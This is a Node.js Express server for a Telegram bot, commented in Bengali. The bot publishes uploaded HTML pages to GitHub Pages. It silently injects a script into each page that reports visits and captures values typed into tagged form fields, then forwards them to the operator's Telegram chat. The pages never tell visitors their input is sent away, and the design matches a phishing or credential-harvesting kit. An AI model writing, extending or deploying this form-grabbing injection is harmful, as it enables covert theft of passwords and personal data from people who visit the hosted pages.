import express from "express";

const app = express();
const PORT = process.env.PORT || 3000;

const BOT_TOKEN = (process.env.BOT_TOKEN || "").trim();
const OWNER_CHAT_ID = (process.env.CHAT_ID || "").trim();

const GITHUB_TOKEN = (process.env.GITHUB_TOKEN || "").trim();
const GH_OWNER = (process.env.GH_OWNER || "").trim();
const GH_REPO = (process.env.GH_REPO || "").trim();
const GH_BRANCH = (process.env.GH_BRANCH || "main").trim();
const GH_FOLDER = (process.env.GH_FOLDER || "hosted-pages").trim().replace(/^\/+|\/+$/g, "");
const GH_PAGES_BASE = (process.env.GH_PAGES_BASE || "").trim().replace(/\/+$/g, "");

// ঐচ্ছিক: দিলে বট আপলোড করা HTML ফাইলে অটোমেটিক ট্র্যাকিং স্ক্রিপ্ট জুড়ে দেবে
// উদাহরণ: https://your-app.onrender.com/track
const TRACK_SERVER_URL = (process.env.TRACK_SERVER_URL || "").trim();

const TG_API = BOT_TOKEN ? `https://api.telegram.org/bot${BOT_TOKEN}` : "";

// CORS Middleware
app.use((req, res, next) => {
  res.setHeader("Access-Control-Allow-Origin", "*");
  res.setHeader("Access-Control-Allow-Methods", "GET, POST, OPTIONS");
  res.setHeader("Access-Control-Allow-Headers", "Content-Type");
  if (req.method === "OPTIONS") return res.sendStatus(204);
  next();
});

app.use(express.json({ limit: "256kb" }));

// Health & Status Endpoint
app.get("/", (_req, res) => {
  res.status(200).json({
    status: "ok",
    service: "tg-html-host-tracker",
    botConfigured: Boolean(BOT_TOKEN && OWNER_CHAT_ID),
    githubConfigured: Boolean(GITHUB_TOKEN && GH_OWNER && GH_REPO)
  });
});

// Telegram Message Sender
async function sendTelegramMessage(chatId, text, extra = {}) {
  if (!TG_API || !chatId) return null;
  try {
    const resp = await fetch(`${TG_API}/sendMessage`, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        chat_id: chatId,
        text,
        disable_web_page_preview: true,
        ...extra
      })
    });
    return await resp.json().catch(() => null);
  } catch (err) {
    console.error("Telegram send error:", err.message);
    return null;
  }
}

// Sanitize Filename
function sanitizeHtmlFilename(rawName = "page.html") {
  const base = String(rawName)
    .split("/")
    .pop()
    .split("\\")
    .pop()
    .replace(/\.html?$/i, "")
    .toLowerCase()
    .replace(/[^a-z0-9-_]+/g, "-")
    .replace(/^-+|-+$/g, "");
  return `${base || `page-${Date.now()}`}.html`;
}

// Inject Tracking Script if TRACK_SERVER_URL is provided and not already present
function injectTrackingScript(html, serverUrl) {
  if (!serverUrl || html.includes("data-tg-tracker-injected")) return html;

  const safeUrl = serverUrl.replace(/"/g, "&quot;");
  const snippet = `
<script data-tg-tracker-injected="true">
(() => {
  const SERVER = "${safeUrl}";
  const PAGE = document.title || location.pathname;

  const send = (payload) => {
    const body = JSON.stringify({
      page: PAGE,
      url: location.href,
      time: new Date().toISOString(),
      ...payload
    });

    if (navigator.sendBeacon) {
      const blob = new Blob([body], { type: "application/json" });
      if (navigator.sendBeacon(SERVER, blob)) return;
    }

    fetch(SERVER, {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body,
      keepalive: true
    }).catch(() => {});
  };

  const collect = (scope = document) => {
    const data = {};
    scope.querySelectorAll("[data-tg]").forEach((el) => {
      const label = el.dataset.tg?.trim();
      const val = el.value?.trim();
      if (label && val) data[label] = val;
    });
    return data;
  };

  send({ event: "visit" });

  document.addEventListener("submit", (e) => {
    const data = collect(e.target);
    if (Object.keys(data).length) send({ event: "submit", data });
  });

  document.addEventListener("click", (e) => {
    const btn = e.target.closest("[data-tg-send]");
    if (!btn) return;
    const data = collect(document);
    if (Object.keys(data).length) send({ event: "click", data });
  });
})();
</script>`;

  if (/<\/body>/i.test(html)) {
    return html.replace(/<\/body>/i, `${snippet}\n</body>`);
  }
  return `${html}\n${snippet}`;
}

// Upload or Update File on GitHub
async function uploadHtmlToGitHub(fileName, htmlContent) {
  if (!GITHUB_TOKEN || !GH_OWNER || !GH_REPO) {
    throw new Error("GitHub env vars missing (GITHUB_TOKEN, GH_OWNER, GH_REPO)");
  }

  const repoPath = GH_FOLDER ? `${GH_FOLDER}/${fileName}` : fileName;
  const encodedPath = encodeURIComponent(repoPath).replace(/%2F/g, "/");
  const apiUrl = `https://api.github.com/repos/${GH_OWNER}/${GH_REPO}/contents/${encodedPath}`;

  const headers = {
    Authorization: `Bearer ${GITHUB_TOKEN}`,
    Accept: "application/vnd.github+json",
    "Content-Type": "application/json",
    "User-Agent": "tg-html-host-bot"
  };

  let existingSha = null;
  const checkResp = await fetch(`${apiUrl}?ref=${encodeURIComponent(GH_BRANCH)}`, { headers });
  if (checkResp.ok) {
    const existing = await checkResp.json();
    if (existing?.sha) existingSha = existing.sha;
  }

  const putResp = await fetch(apiUrl, {
    method: "PUT",
    headers,
    body: JSON.stringify({
      message: `Publish ${repoPath} via Telegram Bot`,
      content: Buffer.from(htmlContent, "utf8").toString("base64"),
      branch: GH_BRANCH,
      ...(existingSha ? { sha: existingSha } : {})
    })
  });

  if (!putResp.ok) {
    const errText = await putResp.text();
    throw new Error(`GitHub upload failed (${putResp.status}): ${errText}`);
  }

  const liveUrl = GH_PAGES_BASE
    ? `${GH_PAGES_BASE}/${repoPath}`
    : `https://${GH_OWNER}.github.io/${GH_REPO}/${repoPath}`;

  return { repoPath, liveUrl };
}

// Download File from Telegram
async function downloadTelegramFileText(fileId) {
  const infoResp = await fetch(`${TG_API}/getFile?file_id=${encodeURIComponent(fileId)}`);
  const info = await infoResp.json();
  if (!info?.ok || !info?.result?.file_path) {
    throw new Error("Telegram file metadata fetch failed");
  }

  const fileUrl = `https://api.telegram.org/file/bot${BOT_TOKEN}/${info.result.file_path}`;
  const fileResp = await fetch(fileUrl);
  if (!fileResp.ok) {
    throw new Error(`Telegram file download failed (${fileResp.status})`);
  }

  return fileResp.text();
}

// Handle Telegram Messages
async function handleTelegramUpdate(update) {
  const msg = update?.message;
  if (!msg) return;

  const chatId = String(msg.chat?.id || "");
  if (OWNER_CHAT_ID && chatId !== OWNER_CHAT_ID) {
    await sendTelegramMessage(chatId, "⛔ এই বটটি শুধুমাত্র অনুমোদিত অ্যাডমিনের জন্য।");
    return;
  }

  if (msg.text === "/start" || msg.text === "/help") {
    await sendTelegramMessage(
      chatId,
      [
        "🤖 *TG HTML Host & Tracker Bot চালু আছে*",
        "",
        "• একটি `.html` ফাইল পাঠালে সেটি GitHub-এ আপলোড হয়ে লাইভ লিংক পাবেন।",
        "• যেসব ফিল্ডের তথ্য চান সেগুলোতে `data-tg=\"লেবেল\"` এবং বাটনে `data-tg-send` (বা `<form>`) রাখুন।",
        `• অটো-স্ক্রিপ্ট ইনজেকশন: ${TRACK_SERVER_URL ? "সক্রিয় ✅" : "নিষ্ক্রিয় (TRACK_SERVER_URL সেট করলে চালু হবে)"}`
      ].join("\n"),
      { parse_mode: "Markdown" }
    );
    return;
  }

  const doc = msg.document;
  if (doc) {
    const isHtml = /\.html?$/i.test(doc.file_name || "") || doc.mime_type === "text/html";
    if (!isHtml) {
      await sendTelegramMessage(chatId, "⚠️ অনুগ্রহ করে একটি বৈধ `.html` ফাইল পাঠান।");
      return;
    }

    await sendTelegramMessage(chatId, `⏳ \`${doc.file_name}\` আপলোড হচ্ছে...`, {
      parse_mode: "Markdown"
    });

    try {
      let htmlContent = await downloadTelegramFileText(doc.file_id);
      if (TRACK_SERVER_URL) {
        htmlContent = injectTrackingScript(htmlContent, TRACK_SERVER_URL);
      }

      const safeName = sanitizeHtmlFilename(doc.file_name);
      const { repoPath, liveUrl } = await uploadHtmlToGitHub(safeName, htmlContent);

      await sendTelegramMessage(
        chatId,
        [
          "✅ *ফাইল সফলভাবে পাবলিশ হয়েছে!*",
          `📄 ফাইল: \`${repoPath}\``,
          `🌐 লিংক: ${liveUrl}`,
          "ℹ️ GitHub Pages-এ নতুন ফাইল লাইভ হতে কয়েক সেকেন্ড থেকে ১ মিনিট লাগতে পারে।"
        ].join("\n"),
        { parse_mode: "Markdown" }
      );
    } catch (err) {
      console.error("Upload error:", err);
      await sendTelegramMessage(chatId, `❌ আপলোড ব্যর্থ হয়েছে: ${err.message}`);
    }
  }
}

// Telegram Long Polling
let pollingOffset = 0;
let pollingActive = false;

async function startTelegramPolling() {
  if (!TG_API || pollingActive) return;
  pollingActive = true;
  console.log("Telegram polling started...");

  while (pollingActive) {
    try {
      const url = `${TG_API}/getUpdates?timeout=25&offset=${pollingOffset}`;
      const resp = await fetch(url);
      if (!resp.ok) {
        await new Promise((r) => setTimeout(r, 3000));
        continue;
      }

      const data = await resp.json();
      if (data?.ok && Array.isArray(data.result)) {
        for (const item of data.result) {
          pollingOffset = item.update_id + 1;
          await handleTelegramUpdate(item);
        }
      }
    } catch (err) {
      console.error("Polling error:", err.message);
      await new Promise((r) => setTimeout(r, 3000));
    }
  }
}

// Tracking Endpoint for Visits & data-tg Inputs
app.post("/track", async (req, res) => {
  try {
    const { event, page, url, data } = req.body || {};
    if (!OWNER_CHAT_ID) {
      return res.status(200).json({ ok: true, warning: "CHAT_ID not configured" });
    }

    if (event === "visit") {
      await sendTelegramMessage(
        OWNER_CHAT_ID,
        `👀 নতুন ভিজিট\n• পেজ: ${String(page || "অজানা").slice(0, 120)}\n• লিংক: ${String(url || "").slice(0, 300)}`
      );
    } else if (data && typeof data === "object") {
      const entries = Object.entries(data)
        .map(([k, v]) => [String(k || "").trim(), String(v ?? "").trim()])
        .filter(([k, v]) => k && v);

      if (entries.length) {
        const lines = entries.map(([k, v]) => `• ${k.slice(0, 80)}: ${v.slice(0, 500)}`).join("\n");
        await sendTelegramMessage(
          OWNER_CHAT_ID,
          `📩 নতুন তথ্য (${String(page || "পেজ").slice(0, 120)})\n${lines}`
        );
      }
    }

    res.status(200).json({ ok: true });
  } catch (err) {
    console.error("/track error:", err);
    res.status(500).json({ ok: false });
  }
});

app.listen(PORT, () => {
  console.log(`Server listening on port ${PORT}`);
  if (!BOT_TOKEN) console.warn("Warning: BOT_TOKEN is not set");
  if (!OWNER_CHAT_ID) console.warn("Warning: CHAT_ID is not set");
  startTelegramPolling();
});
